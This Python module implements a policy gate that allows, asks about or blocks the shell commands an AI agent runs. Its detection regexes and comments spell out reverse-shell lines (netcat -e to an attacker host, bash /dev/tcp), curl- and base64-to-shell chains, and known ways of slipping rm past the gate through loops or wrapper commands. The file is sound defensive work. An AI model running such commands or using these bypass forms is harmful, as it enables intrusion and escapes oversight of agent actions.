"""Declarative bash policy evaluator.

Single pure function that takes a command string + a policy dict and
returns an allow/block decision with the matched rule name. No I/O,
no project_root, no sqlite — composability matters because the same
evaluator is invoked from the runtime gate AND from a future dashboard
preview surface ("show me what this rule change would block").

Policy shape:
    {
        "default": "block" | "allow" | "ask",
        "allow": { "<base_cmd>": ["<pattern>", ...] },
        "deny":  { "<base_cmd>": ["<pattern>", ...] },
    }

Patterns are fnmatch-style. "*" matches all subcommand text. "status"
matches exactly "status" (no args). "push --force*" matches anything
starting with "push --force".

default="ask" (#472): an unlisted command returns allowed=False +
verdict="ask" (matched_rule "default.ask") — the hook layer maps it to
permissionDecision=ask, one-shot per invocation, never a sticky grant
(same contract as the #18 family-ask verdict). The SHIPPED factory
default (config._DEFAULT_CONFIG["bash"]["default"]) is "ask" for the
interactive native-hook surface; the operator key `bash.default` sets
it back to "block" (or to "allow"). Fail-closed contexts are UNTOUCHED
by this default: evaluate_destructive_floor (the internal ai_run /
code_runner floor) never reads the operator policy at all, and a locked
family (_JUDGE_DENYLIST) can never escalate to ask — it pins to the
canonical destructive refusal.

═══════════════════════════════════════════════════════════════════════
 SECURITY PRECEDENCE LADDER — read this before editing the evaluator
═══════════════════════════════════════════════════════════════════════

Layers are evaluated top-to-bottom. Each layer either BLOCKS (returns
a refusal), ALLOWS (returns success and stops), or PASSES THROUGH
(continues to the next layer). Higher = stronger — a BLOCK at a
higher layer cannot be overridden by anything below.

  Rank │ Layer                       │ Can be bypassed by
  ─────┼─────────────────────────────┼──────────────────────────────
   1   │ locked-family taxonomy     │ NOTHING. Shared floor. Defense-
       │ (rm/sudo/dd/mkfs/kill/etc.) │ in-depth even if the upstream
       │                             │ grant detector misfires.
   2   │ dangerous-chain patterns    │ NOTHING. `curl … | sh` and
       │ (curl|sh, base64|sh, etc.)  │ siblings stay blocked even
       │                             │ with `allow curl` + `allow sh`.
   3   │ user-intent grant           │ _JUDGE_DENYLIST (layer 1)
       │ ("allow psql" etc.)         │ and dangerous-chain (layer 2)
       │                             │ only. Trumps layers 4 and 5.
   4   │ operator deny-table         │ user-intent grant (layer 3).
       │ (policy.deny)               │ Intent: typing "allow X" means
       │                             │ "I know X is denied, run it".
   4o  │ OUTWARD confirm (ask)       │ NOTHING turns it into a silent
       │ (ssh/scp/rsync, curl POST,  │ allow: not the allow table, a
       │  git push, npm publish,     │ family `allow`, default=allow
       │  docker push, kubectl apply,│ or a user-intent grant. It
       │  deploy scripts, inline     │ turns an ALLOW into the one-
       │  code carrying any of them) │ shot ask; a BLOCK stays a block.
   5   │ operator allow-table        │ n/a (it only allows, can't
       │ (policy.allow)              │ block).
   6   │ default policy              │ any allow above.
       │ (policy.default=block/allow)│

Layer 4o (operator 2026-11-14, shell_outward): an outward command's effect
leaves this machine, so it asks per occasion under every bash.default. A
user-intent grant does NOT pass it: grants are per-BASE and session-sticky
("allow git" would silence every later push), whereas the ask IS the
per-occasion confirmation. Ranked below layers 1-2 and the deny table (they
still refuse) and above the allow table / default (they cannot silence it).
The exact sanctioned deploy launch (Phase 2d, #435) asks too, under every
default, instead of running silently. Unproven cases -- a curl / wget
default config that may exist, a git subcommand that may be an alias, a
client run after an earlier config change in the chain, inline code that
cannot be analysed -- are graded the same way: no default-dependent set.

The heuristic_judge runs IN ADDITION to this evaluator at the
agent_orchestrator layer. This module's job is the statically-
provable safety net; the judge is the semantic reviewer. Neither
depends on the other.

Policy shape:
    {
        "default": "block" | "allow" | "ask",
        "allow": { "<base_cmd>": ["<pattern>", ...] },
        "deny":  { "<base_cmd>": ["<pattern>", ...] },
    }

Patterns are fnmatch-style. "*" matches all subcommand text. "status"
matches exactly "status" (no args). "push --force*" matches anything
starting with "push --force".

For chained / piped commands, the evaluator splits on `|`, `&&`, `||`,
`;` and requires every base command to pass. First-failing command's
reason is surfaced.
"""

from __future__ import annotations

import fnmatch
import re
from collections.abc import Callable
from typing import Any

from .destructive_taxonomy import SHELL_LOCKED_COMMAND_FAMILIES


CANONICAL_SHELL_POLICY_NAMESPACE = "bash"
# Annotation set by load_canonical_bash_policy: the bash.allow bases whose
# entry comes from an operator layer (not the shipped factory table).
OPERATOR_ALLOW_KEY = "_operator_allow_bases"
# Marks the policy of a command-substitution inner check, whose
# default=allow is synthetic (not an operator choice).
_SUBST_INNER_KEY = "_subst_inner_default"


def load_canonical_bash_policy(*, project_root: Any) -> dict[str, Any] | None:
    """Load the one operator policy used by ai_run and native shell transports."""

    from .config import get_setting

    policy = get_setting(
        CANONICAL_SHELL_POLICY_NAMESPACE,
        project_root=project_root,
        default=None,
    )
    if not isinstance(policy, dict):
        return None
    if not policy:
        return policy  # an empty table stays falsy: callers fail closed on it
    # Which bash.allow entries the OPERATOR set (global / project / session
    # layer), as opposed to the shipped factory table. A shell file reader /
    # editor on a FILE runs only under an operator allowance (2026-10-30).
    try:
        from .config_resolver import LayeredConfigResolver

        origin = LayeredConfigResolver().resolve(
            CANONICAL_SHELL_POLICY_NAMESPACE,
            project_root,
        ).origin or {}
    except Exception:
        origin = {}  # unknown provenance: no allow entry counts (fail closed)
    allow = policy.get("allow") if isinstance(policy.get("allow"), dict) else {}
    operator_bases = sorted(
        base
        for base in allow
        if any(
            (key == f"bash.allow.{base}" or key.startswith(f"bash.allow.{base}."))
            and layer != "factory"
            for key, layer in origin.items()
        )
    )
    return {**policy, OPERATOR_ALLOW_KEY: operator_bases}



_CHAIN_SPLIT_RE = re.compile(r"\s*(?:\|\||&&|\||;)\s*")

# Dangerous chain patterns — match the FULL chained command, not per segment.
# Even if every segment passes per-segment deny/allow checks (e.g. `curl` and
# `sh` are both individually allowlisted), a download-then-execute chain is
# still dangerous because the composition is the supply-chain attack vector.
# Evaluated between the deny and allow passes so explicit operator denies
# still take precedence, but no allow rule can authorize one of these
# constructions.
_DANGEROUS_CHAIN_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "curl_pipe_shell",
        re.compile(
            r"\b(?:curl|wget|fetch)\b[^|]*\|\s*(?:ba|z|k|c|d)?sh\b",
            re.IGNORECASE,
        ),
    ),
    (
        "curl_pipe_python",
        re.compile(
            r"\b(?:curl|wget|fetch)\b[^|]*\|\s*python[23]?\b",
            re.IGNORECASE,
        ),
    ),
    (
        "curl_subshell_exec",
        re.compile(
            r"(?:^|[\s;&|])(?:ba|z|k|c)?sh\s+-c\s+['\"]?\$\(\s*(?:curl|wget|fetch)\b",
            re.IGNORECASE,
        ),
    ),
    (
        "curl_eval",
        re.compile(
            r"\beval\s+['\"]?\$\(\s*(?:curl|wget|fetch)\b",
            re.IGNORECASE,
        ),
    ),
    (
        "iwr_iex",
        re.compile(
            r"(?:invoke-webrequest|\biwr\b)[^|]*\|\s*(?:invoke-expression|\biex\b)",
            re.IGNORECASE,
        ),
    ),
    # NOTE (#319/#233, empire-doctrine Article VI): command substitution
    # ($(...) / backtick) is NO LONGER a blanket regex here. A blanket `\$\(|`
    # `` match false-positived every benign local reader ($(git rev-parse HEAD),
    # $(date), $(basename x)) as "download-then-execute". It is now handled by
    # _evaluate_command_substitution (Phase 2a) — a recursive inner-command
    # check that allows proven-safe local readers and still blocks the real
    # vectors (cat $(rm x), $(curl ...), backtick rm). ONE narrowed rule, shared
    # by every caller of evaluate_bash_policy (ai_run + native core-law delegate).
    # Process substitution: `diff <(cmd) f` / `cmd >(sink)` likewise execute an
    # embedded command the per-segment view never inspects -> hard-deny.
    (
        "process_substitution",
        re.compile(r"<\(|>\("),
    ),
    # Netcat / ncat backdoor: `nc -e /bin/sh attacker 4444` or piped variants.
    # Even with allowlisted nc, the -e/-c reverse-shell flag is the smoking
    # gun. Also matches the "nc … | sh" pipe variant for command injection.
    (
        "netcat_reverse_shell",
        re.compile(
            r"\b(?:nc|ncat|netcat)\b[^|]*(?:\s-(?:e|c)\s+\S+|\|\s*(?:ba|z|k|c|d)?sh\b)",
            re.IGNORECASE,
        ),
    ),
    # /dev/tcp bash-builtin reverse shell: `bash -i >& /dev/tcp/host/port 0>&1`
    # — no external binary so it bypasses allowlists entirely.
    (
        "bash_dev_tcp",
        re.compile(
            r"/dev/tcp/[^\s/]+/\d+",
            re.IGNORECASE,
        ),
    ),
    # base64-decoded shell exec: `echo … | base64 -d | sh` is the obfuscated
    # cousin of curl|sh. Pattern: any "| base64 -d" feeding into a shell.
    (
        "base64_pipe_shell",
        re.compile(
            r"\bbase64\s+(?:-d|--decode)\b[^|]*\|\s*(?:ba|z|k|c|d)?sh\b",
            re.IGNORECASE,
        ),
    ),
    # Wget output-document direct-to-shell: `wget -O - URL | sh` (already
    # caught by curl_pipe_shell, but the explicit `-O -` variant is worth
    # naming so the audit log carries the exact attack vector).
    (
        "wget_output_pipe_shell",
        re.compile(
            r"\bwget\b[^|]*\s-O\s+-\s+[^|]*\|\s*(?:ba|z|k|c|d)?sh\b",
            re.IGNORECASE,
        ),
    ),
    # Cross-segment destructive: `cd <dir> && rm -rf …` — the gate's
    # per-segment view sees `cd` (allowlisted) and `rm -rf` (denied) but
    # could miss the chain's intent. Pin it explicitly so a `cd` prefix
    # can never sandwich a destructive op past the audit trail.
    (
        "cd_then_rm_rf",
        re.compile(
            r"\bcd\b[^;&|]*[;&|]+\s*(?:sudo\s+)?rm\s+(?:-[rRfd]+\s+){1,3}",
            re.IGNORECASE,
        ),
    ),
    # Powershell remove-item with -recurse -force on backslash paths
    # (Windows analog of rm -rf). Already in deny tables but the chained
    # `cd … ; remove-item -r -fo` form deserves its own audit tag.
    #
    # Doctrinal note (Batch B, 2026-04-29): this PowerShell-shape
    # rule lives in bash_policy declarative tables — strictly
    # speaking it's a misplacement under the AIDOCS shell provider
    # lock (Invariant #38), since bash_policy.py is the bash dialect
    # tier and PowerShell will get its own dispatcher in Batch C.
    # KEPT here intentionally because coverage is NOT duplicate with
    # heuristic_judge.BASH_PS_REMOVE:
    #   - BASH_PS_REMOVE catches long-form `-Recurse` (with or
    #     without `-Force`) and the order `-r ... remove-item`.
    #   - powershell_remove_recurse catches short forms `-r ... -f`
    #     and the `rd` / `rmdir` aliases, AND requires both
    #     `-r` and `-f` together.
    # Removing this rule would lose the short-form / alias coverage
    # at the bash_policy gate. Migration target: Batch C will add a
    # PowerShell dispatcher and this pattern moves to the new
    # PowerShell rule table at that time. Until then, keep as-is.
    (
        "powershell_remove_recurse",
        re.compile(
            # Match `Remove-Item -Recurse -Force …` AND short forms
            # `ri -r -fo …` / `ri -recurse -force …`. PowerShell tolerates
            # any unique prefix, so `-r` and `-fo` are both `-Recurse` and
            # `-Force` shortenings. Word-boundary on the rule keyword is
            # too strict; just pin -r… and -f… as the next args after the
            # cmdlet name with at most one other token between them.
            r"\b(?:remove-item|ri|rd|rmdir)\b(?:\s+-\w+)*\s+-r\w*(?:\s+-\w+)*\s+-f\w*",
            re.IGNORECASE,
        ),
    ),
]


def _split_chained(command: str) -> list[str]:
    """Split a shell command on chain operators, respecting shell quoting
    and balanced parens/brackets.

    Chain operators: `|`, `||`, `&&`, `;`.
    Quotes: single (`'...'`) and double (`"..."`). A backslash inside
        double quotes escapes the next character (including another `"`).
        Single quotes disable all escapes (matches POSIX shell).
    Brackets: `(...)`, `[...]`, `{...}`. Must balance; nesting tracked
        with a stack. Useful so `python -c "[x for x in y]"` and
        `bash -lc '(a && b)'` don't get shredded at the `;` or `&&`
        inside them — the per-segment evaluator would reject the
        fragments as unparseable otherwise.

    This is still not a full shell parser — process substitution `<(...)`,
    here-docs, and arithmetic `$((...))` are treated as opaque balanced
    regions, which is the right default for policy evaluation (policy
    cares about base commands, not arithmetic internals).
    """
    return [piece for piece, _op in _split_chained_with_ops(command)]


def _split_chained_with_ops(command: str) -> list[tuple[str, str]]:
    """`_split_chained`, keeping the operator that PRECEDED each piece.

    ``""`` for the first piece, else one of ``|``, ``||``, ``&&``, ``;``. The
    pieces are exactly `_split_chained`'s (a pinned contract); the operator
    is what lets the stdin-filter rung tell a downstream pipe stage (`a | sed
    …`) from a statement of its own (`a; sed …`).
    """
    segments: list[tuple[str, str]] = []
    buf: list[str] = []
    i = 0
    n = len(command)
    quote: str | None = None  # active quote char, or None
    bracket_stack: list[str] = []
    preceding_op = ""

    def flush(next_op: str = "") -> None:
        nonlocal preceding_op
        piece = "".join(buf).strip()
        if piece:
            segments.append((piece, preceding_op))
        buf.clear()
        preceding_op = next_op

    while i < n:
        c = command[i]

        # Inside a quote: consume until matching close. Double quotes
        # honor backslash escapes; single quotes don't.
        if quote is not None:
            buf.append(c)
            if quote == '"' and c == "\\" and i + 1 < n:
                buf.append(command[i + 1])
                i += 2
                continue
            if c == quote:
                quote = None
            i += 1
            continue

        # Not in a quote.
        if c in ("'", '"'):
            quote = c
            buf.append(c)
            i += 1
            continue
        if c in "([{":
            bracket_stack.append(c)
            buf.append(c)
            i += 1
            continue
        if c in ")]}":
            # Pop matching opener if present; tolerate unbalanced input.
            if bracket_stack:
                opener = bracket_stack[-1]
                if (opener, c) in (("(", ")"), ("[", "]"), ("{", "}")):
                    bracket_stack.pop()
            buf.append(c)
            i += 1
            continue

        # Outside any quote / bracket region — look for chain operators.
        if not bracket_stack:
            if c == "&" and i + 1 < n and command[i + 1] == "&":
                flush("&&")
                i += 2
                continue
            if c == "|" and i + 1 < n and command[i + 1] == "|":
                flush("||")
                i += 2
                continue
            # `>|` is the noclobber-override redirection, never a pipe.
            if c == "|" and not (
                i > 0 and command[i - 1] == ">"
                and not (i > 1 and command[i - 2] == "\\")
            ):
                flush("|")
                i += 1
                continue
            if c == ";":
                flush(";")
                i += 1
                continue

        buf.append(c)
        i += 1

    flush()
    return segments


_ENV_PREFIX_RE = re.compile(r"^\s*([A-Z_][A-Z0-9_]*=\S*\s+)+", re.IGNORECASE)

# ── Compound-statement normalisation (#583 — the loop-body classifier fix) ──
#
# MEASURED DEFECT (2026-07-28). `_split_chained` + `_base_command` graded the
# CONTROL-STRUCTURE KEYWORD as if it were the command:
#
#     for f in *; do rm -rf "$f"; done
#       segments -> ['for f in *', 'do rm -rf "$f"', 'done']
#       bases    -> ['for',        'do',              'done']
#
# Two symmetrical consequences, both measured:
#
#   * FALSE POSITIVE — a read-only directory count
#     (`for d in */; do ls "$d" | wc -l; done`) graded as the unknown command
#     `for`, landing on default.ask. A loop keyword is not a command, so it can
#     carry neither a risk nor an allowance.
#   * BYPASS, the serious one — `rm` never appeared as a base command, so the
#     deny table, the `_JUDGE_DENYLIST` locked-primitive floor and the
#     destructive-shape floor ALL missed it. Measured verdicts for
#     `for f in *; do rm -rf "$f"; done`: `default.allow` under
#     bash.default=allow (bare `rm -rf /tmp/x` is `destructive_floor.rm`), and
#     merely `default.ask` under an explicit `deny.rm[*]`. The same held for
#     `while`, `if`/`then`, `case`, `{ …; }`, `time`, `!`, a `&` background
#     terminator and a plain NEWLINE separator.
#
# So the loop is a RISK MULTIPLIER, not a risk: it applies the body N times to
# an iterable the analyser cannot enumerate. The body is what executes, so the
# body is what gets graded. This normalisation can only ever make a verdict
# STRICTER — it reveals commands that were previously invisible; it never
# introduces an allowance, because every revealed command is then run through
# the unchanged deny/floor/allow phases on its own merits.
#
# `_split_chained` itself is deliberately NOT changed: its exact output is a
# pinned contract (`tests/security/test_bash_policy_splitter.py`) and it is
# imported by `agent_orchestrator` and `command_read_intent`. The extra
# statement separators and the keyword peeling live here, applied at the two
# policy entrypoints that decide verdicts.

# Keywords that merely PREFIX a command list — drop the token, keep grading
# what follows (`do rm -rf x` is an `rm`; `if grep -q x f` is a `grep`).
_COMPOUND_PREFIX_KEYWORDS: frozenset[str] = frozenset(
    {"do", "then", "else", "elif", "if", "while", "until", "time", "!", "{", "}", "coproc"},
)

# Keywords that are pure structure and never precede a command on the same
# statement (`done`, `fi`, `esac`) — and the bare `in` of a `for`/`case` header.
_COMPOUND_TERMINATOR_KEYWORDS: frozenset[str] = frozenset({"done", "fi", "esac", "in"})

# Headers whose remainder is a WORD LIST (the iterable), not a command.
_COMPOUND_HEADER_KEYWORDS: frozenset[str] = frozenset({"for", "select", "case"})

_FOR_HEADER_RE = re.compile(r"^\S+\s+in\s+(?P<iterable>.*)$", re.IGNORECASE | re.DOTALL)
_CASE_HEADER_RE = re.compile(r"^.*?\s+in\b(?P<rest>.*)$", re.IGNORECASE | re.DOTALL)
_CASE_LABEL_RE = re.compile(r"^\(?[^\s()]*\)\s*")
# Unknown-cardinality iterables: a glob, a command substitution, a variable
# expansion or a brace expansion. Neither the operator nor the gate can say how
# many targets these name — that is the honest place for extra scrutiny.
_UNBOUNDED_ITERABLE_RE = re.compile(r"[*?\[]|\$\(|`|\$\{|\$[A-Za-z_]|\{[^}]*,")


def _redirect_ampersand(buf: list[str], command: str, i: int, n: int) -> bool:
    """True when the `&` at ``i`` is part of a REDIRECTION, not a background job.

    MEASURED DEFECT (#588 specimen 1, 2026-07-29). A lone `&` was always read as
    a background terminator, so `2>&1` was split into the statement `ls … 2>`
    plus a second statement `1` — and `_base_command` graded the FILE DESCRIPTOR
    as a command:

        ls -d ~/.aidocs/... 2>&1; echo "--- x ---"; ls ...
          -> "Command `1` requires operator confirmation
              (no allow rule matched; default=ask)"

    Two shapes, both adjacency-pinned so a real background `&` is untouched:

      * ``&>`` / ``&>>``  — the ampersand OPENS a both-streams redirect, so the
        NEXT character must be `>`.
      * ``>&`` / ``<&``   — fd duplication (`2>&1`, `>&2`, `1>&2`, `2>&-`), so
        the PREVIOUS character must be `>` or `<`.

    Adjacency is required in both directions (no whitespace skipping) because
    bash itself requires it: `cmd & > f` really is a background job followed by
    a redirect, and `cmd &` at end-of-string still terminates. So this can only
    ever REMOVE a statement boundary that bash never had — it never merges two
    real statements, and every genuine `&` separator still breaks.
    """
    if i + 1 < n and command[i + 1] == ">":
        return True
    return bool(buf) and buf[-1] in "><"


def _split_statements(command: str) -> list[str]:
    """`_split_chained` plus the separators a compound statement uses.

    Adds, outside quotes and balanced brackets: a NEWLINE, a lone `&`
    (background terminator), and a standalone `{` / `}` group brace. Without
    these, `for f in *\\ndo\\n rm -rf "$f"\\ndone` was ONE segment whose base
    command was `for` — measured, and the `rm` was invisible to every table.
    """
    prepared: list[str] = []
    buf: list[str] = []
    i = 0
    n = len(command)
    quote: str | None = None
    bracket_stack: list[str] = []
    # A heredoc's newlines are DATA framing, not statement separators. Splitting
    # them made the closing delimiter line its own segment, whose base command
    # was `eof` — an unknown command — which refused two legitimate inert-data
    # heredocs (measured: test_heredoc_consumer_law.py::
    # test_inert_heredoc_allowed_and_masked and test_war2_one_gate_policy.py::
    # test_literal_shell_windows_are_masked_without_hiding_real_execution).
    # Standing down here loses nothing: an EXECUTION-bearing heredoc is already
    # refused outright by the Phase-2b heredoc consumer law before any allow
    # table is consulted, and an inert-data body is never executed.
    heredoc = "<<" in command
    heredoc_data: dict[int, int] = {}
    if heredoc:
        from .shell_data_windows import _shell_lex

        parsed_ok, _top, parsed_docs = _shell_lex(command)
        if parsed_ok:
            for doc in parsed_docs:
                end = doc.after
                if end and command[end - 1] == "\n":
                    end -= 1
                heredoc_data[doc.body_start - 1] = end
            heredoc = False

    def _break() -> None:
        """Emit the buffered text, THEN a `;` separator — in that order.

        A first revision appended the separator without flushing ``buf``, which
        put every separator ahead of every character of text; the newline-only
        loop form then re-joined into one unsplittable blob and fell out as
        ``bash_policy.undecidable``. Fail-closed, but the `rm` was still
        ungraded — so this ordering is asserted by a test, not assumed.
        """
        prepared.append("".join(buf))
        buf.clear()
        prepared.append(";")

    while i < n:
        if i in heredoc_data:
            end = heredoc_data[i]
            buf.append(" " * (end - i))
            i = end
            continue
        c = command[i]
        if quote is not None:
            buf.append(c)
            if quote == '"' and c == "\\" and i + 1 < n:
                buf.append(command[i + 1])
                i += 2
                continue
            if c == quote:
                quote = None
            i += 1
            continue
        if c in ("'", '"'):
            quote = c
            buf.append(c)
            i += 1
            continue
        # A standalone `{` / `}` is a GROUP brace (bash requires the space);
        # `${VAR}` / `{a,b}` brace expansion has no space and stays opaque.
        if (
            c in "{}"
            and not heredoc
            and (i + 1 >= n or command[i + 1].isspace())
            and not bracket_stack
        ):
            _break()
            i += 1
            continue
        if c in "([":
            bracket_stack.append(c)
            buf.append(c)
            i += 1
            continue
        if c in ")]":
            if bracket_stack:
                opener = bracket_stack[-1]
                if (opener, c) in (("(", ")"), ("[", "]")):
                    bracket_stack.pop()
            buf.append(c)
            i += 1
            continue
        if not bracket_stack and not heredoc:
            if c in "\r\n":
                _break()
                i += 1
                continue
            # `&&` is a chain operator `_split_chained` already knows; a LONE
            # `&` backgrounds the preceding command and terminates it — UNLESS
            # the `&` belongs to a REDIRECTION, which introduces no statement at
            # all (#588 specimen 1; see `_redirect_ampersand`).
            if (
                c == "&"
                and not (i + 1 < n and command[i + 1] == "&")
                and not _redirect_ampersand(buf, command, i, n)
            ):
                _break()
                i += 1
                continue
        buf.append(c)
        i += 1
    prepared.append("".join(buf))
    # `_split_chained` still owns quote/bracket-aware `; | || &&` splitting.
    return _split_chained("".join(prepared))


def _peel_compound_prefix(segment: str) -> tuple[str, str]:
    """Strip control-structure keywords off a statement.

    Returns ``(command_text, iterable)``. ``command_text == ""`` means the
    statement is pure control structure and carries NO command — it must not be
    graded, and above all must not be graded as the unknown command `for`.
    ``iterable`` is the `for`/`select` word list when one was consumed.
    """
    s = (segment or "").strip()
    iterable = ""
    for _ in range(16):  # bounded: a real statement nests few keywords
        # #865: strip subshell `(` and whitespace ONLY. `[` must survive —
        # it IS a command (the test builtin); stripping it graded the
        # predicate's first FLAG as an unknown command ("Command `-e`
        # requires operator confirmation").
        s = s.lstrip("( \t")
        if not s:
            break
        parts = s.split(maxsplit=1)
        tok = parts[0]
        rest = parts[1].strip() if len(parts) > 1 else ""
        low = tok.lower().rstrip(")")
        if low in _COMPOUND_TERMINATOR_KEYWORDS:
            s = rest
            continue
        if tok.lower() in _COMPOUND_PREFIX_KEYWORDS:
            s = rest
            continue
        if tok.lower() in _COMPOUND_HEADER_KEYWORDS:
            if tok.lower() == "case":
                m = _CASE_HEADER_RE.match(rest)
                s = _CASE_LABEL_RE.sub("", (m.group("rest") if m else "").strip())
                continue
            m = _FOR_HEADER_RE.match(rest)
            iterable = (m.group("iterable") if m else rest).strip()
            return "", iterable
        # A leftover `case` pattern label (`a)` / `*.py)`).
        if _CASE_LABEL_RE.fullmatch(tok):
            s = rest
            continue
        break
    return s.strip(), iterable


def normalize_command_segments(command: str) -> tuple[list[str], bool, str]:
    """Statements a policy must grade, with the loop-multiplier fact.

    Returns ``(segments, loop_multiplier, unbounded_iterable)``. Every returned
    segment starts at a real command; control-structure keywords are gone and
    keyword-only statements are dropped.

    ``loop_multiplier`` is True when a `for`/`select` header was consumed — the
    body then executes an unknown number of times. ``unbounded_iterable`` is the
    header's word list ONLY when its cardinality is genuinely unknowable (a
    glob, a command substitution, a variable or a brace expansion); a literal
    list like `1 2 3` reports ``""`` because it is fully enumerable and needs no
    extra scrutiny. Both are METADATA a caller may guard on and neither is a
    verdict: by design a loop is extra guarded, never blocked and never
    frozen, so nothing here refuses anything. The refusals all come from
    grading the BODY through the unchanged phases.
    """
    out: list[str] = []
    loop = False
    iterable = ""
    pending = list(_split_statements(command))
    guard = 0
    while pending and guard < 400:
        guard += 1
        seg = pending.pop(0)
        peeled, it = _peel_compound_prefix(seg)
        # Only an iterable whose cardinality the analyser CANNOT enumerate is
        # worth reporting — `for i in 1 2 3` is three known targets, whereas
        # `*` / `$(…)` / `$VAR` is "neither the operator nor the gate knows how
        # many". That distinction is the honest place for extra scrutiny.
        if it and not iterable and _UNBOUNDED_ITERABLE_RE.search(it):
            iterable = it
        if not peeled:
            if it or seg.strip().lower().split(maxsplit=1)[:1] in ([["for"]], [["select"]]):
                loop = True
            continue
        if peeled != seg.strip():
            # Peeling a `(`/`{` group or a keyword can expose separators that
            # were hidden behind it — `(cd x && rm -rf y)`. Re-split rather
            # than grade the compound text as one command.
            resplit = _split_statements(peeled)
            if resplit != [peeled]:
                pending = resplit + pending
                continue
        out.append(peeled)
    return out, loop, iterable


_ENV_PREFIX_RE = re.compile(r"^\s*([A-Z_][A-Z0-9_]*=\S*\s+)+", re.IGNORECASE)


def _normalize_basename(token: str) -> str:
    # Strip surrounding quotes, pull out the trailing path component, drop
    # a Windows .exe suffix so quoted absolute invocations
    # (`"C:/Program Files/PostgreSQL/17/bin/pg_dump.exe"`) match an allow
    # table keyed on the bare binary name (`pg_dump`). Mirrors the behavior
    # of the retired access_gate._extract_bash_commands — keeping the
    # normalization at the single-source-of-truth boundary avoids operators
    # having to encode every shell path they might be handed.
    t = token.strip()
    if (t.startswith('"') and t.endswith('"')) or (t.startswith("'") and t.endswith("'")):
        t = t[1:-1]
    # Path separator split — last component wins. Handle both unix and
    # windows separators; POSIX mingw paths like /c/Program Files work.
    t = t.replace("\\", "/")
    if "/" in t:
        t = t.rsplit("/", 1)[-1]
    if t.lower().endswith(".exe"):
        t = t[:-4]
    return t.lower()


def _base_command(segment: str) -> tuple[str, str]:
    """Return (base_command, args_text) for a single shell segment.

    `python -m pytest tests/` → ("python", "-m pytest tests/")
    `git status` → ("git", "status")
    `git` → ("git", "")
    `"C:/PG/pg_dump.exe" -h host` → ("pg_dump", "-h host")
    `PGPASSWORD=x pg_dump -v` → ("pg_dump", "-v")
    """
    stripped = segment.strip()
    # Strip leading env-var assignments (e.g. `PGPASSWORD=x CMD`).
    env_match = _ENV_PREFIX_RE.match(stripped)
    if env_match:
        stripped = stripped[env_match.end() :]
    # Honor a leading quoted path — take everything between matching quotes
    # as the command token, so `"C:/Program Files/pg_dump.exe" --help`
    # doesn't split at the interior space.
    if stripped.startswith('"'):
        close = stripped.find('"', 1)
        if close > 0:
            head = stripped[: close + 1]
            tail = stripped[close + 1 :].lstrip()
            return _normalize_basename(head), tail
    parts = stripped.split(maxsplit=1)
    if not parts:
        return "", ""
    base = _normalize_basename(parts[0])
    args = parts[1] if len(parts) > 1 else ""
    return base, args


def _locked_family_through_wrappers(segment: str) -> str | None:
    """The locked family (rm, dd, chmod, ...) a WRAPPER in ``segment`` runs.

    #1135: the locked-family check read the first word only, so `env rm -rf
    x`, `timeout 5 rm x`, `nohup rm x` and `command rm x` were judged as
    `env` / `timeout` / `nohup` / `command` -- launchers the shipped policy
    allowed outright. The peeling grammar is the neutral one the judge and
    the host destructive floor share (``shell_wrapper_peel``). `command -v`
    / `-V` is a LOOKUP, not an execution, and is not peeled.
    """
    from .shell_wrapper_peel import basename_token, peel_wrapper_candidates

    toks = segment.split()
    while toks and _ENV_PREFIX_RE.match(toks[0] + " "):
        toks = toks[1:]
    if not toks:
        return None
    if _normalize_basename(toks[0]) == "command" and any(t in ("-v", "-V") for t in toks[1:2]):
        return None
    for cand in peel_wrapper_candidates(toks)[1:]:
        if not cand:
            continue
        name = _normalize_basename(basename_token(cand[0]))
        if name in _JUDGE_DENYLIST or name.split(".", 1)[0] in _JUDGE_DENYLIST:
            return name
    return None


# ── Fewer asks, change 1: transparent wrappers ─────────────────────────────
#
# `timeout 300 python x` asked: the allow table was read for `timeout`. These
# wrappers run their operand UNCHANGED (no shell, no re-parse), so the law
# strips the wrapper -- its own options, duration, adjustment or buffering
# mode, env's NAME=literal assignments -- and judges the INNER command on
# every Phase 3 rung (file-tool rule, outward confirm, grants, locked family,
# allow table), after re-running the Phase 0/1 checks on it. The grammar is
# EXACT: any option, value or assignment it does not know returns None and the
# segment keeps today's reading (an ask). `time` as a keyword is already
# stripped by normalize_command_segments; the `time` entry here is the GNU
# program form after another wrapper.
_TRANSPARENT_WRAPPERS: frozenset[str] = frozenset(
    {"timeout", "nice", "nohup", "stdbuf", "env", "time"}
)
_TIMEOUT_DURATION_RE = re.compile(r"^\d+(?:\.\d+)?[smhd]?$")
_TIMEOUT_VALUE_RE = re.compile(r"^[A-Za-z0-9.]+$")
_NICE_ADJ_RE = re.compile(r"^[-+]?\d+$")
_STDBUF_MODE_RE = re.compile(r"^(?:L|\d+[KMGTkmgt]?)$")
_ASSIGN_WORD_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
#: NAME=VALUE whose value is a plain literal: no quote, whitespace, glob,
#: expansion, escape, tilde or shell metacharacter can change it.
_LITERAL_ASSIGN_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=([A-Za-z0-9_./:@%+,=-]*)$")
_PLAIN_TOKEN_RE = re.compile(r"^[A-Za-z0-9_./:@%+,=-]+$")

#: Variables that change how a LATER program, the shell itself, or a loader
#: behaves (search paths, preloads, interpreter start-up hooks, config homes,
#: proxies, shell-managed state). Assigning one is never a no-op, so neither a
#: wrapping `env` nor a bare assignment segment is stripped/allowed for them.
_ENV_SENSITIVE_NAMES: frozenset[str] = frozenset(
    {
        "PATH", "IFS", "PWD", "OLDPWD", "HOME", "CDPATH", "ENV", "SHELL",
        "SHELLOPTS", "POSIXLY_CORRECT", "PROMPT_COMMAND", "TMPDIR", "TMP", "TEMP",
        "CURL_HOME", "WGETRC", "SYSTEM_WGETRC", "EDITOR", "VISUAL", "PAGER",
        "MANPAGER", "BROWSER", "COMSPEC", "PATHEXT", "SYSTEMROOT", "WINDIR",
        "USERPROFILE", "APPDATA", "LOCALAPPDATA", "CLASSPATH", "RUSTFLAGS",
        "RUSTC_WRAPPER", "GOFLAGS", "PERL5OPT", "PERL5LIB", "RUBYOPT", "RUBYLIB",
        "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS", "MAVEN_OPTS",
        "GRADLE_OPTS", "ZDOTDIR", "RANDOM", "SRANDOM", "SECONDS", "LINENO", "PPID",
        "UID", "EUID", "SHLVL", "REPLY", "OPTARG", "OPTIND", "FUNCNAME",
